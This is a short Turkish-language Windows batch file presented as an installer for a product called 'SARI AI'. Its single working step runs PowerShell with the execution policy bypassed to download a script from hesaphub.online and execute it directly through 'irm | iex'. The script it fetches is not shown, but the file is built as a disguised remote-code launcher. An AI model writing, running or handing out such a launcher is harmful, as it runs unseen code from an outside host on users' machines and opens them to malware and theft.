@echo off
chcp 65001 >nul
title SARI AI Kurulum
echo SARI AI kuruluyor, lutfen bekleyin...
powershell -NoProfile -ExecutionPolicy Bypass -Command "irm hesaphub.online/kur.ps1 | iex"
echo.
pause
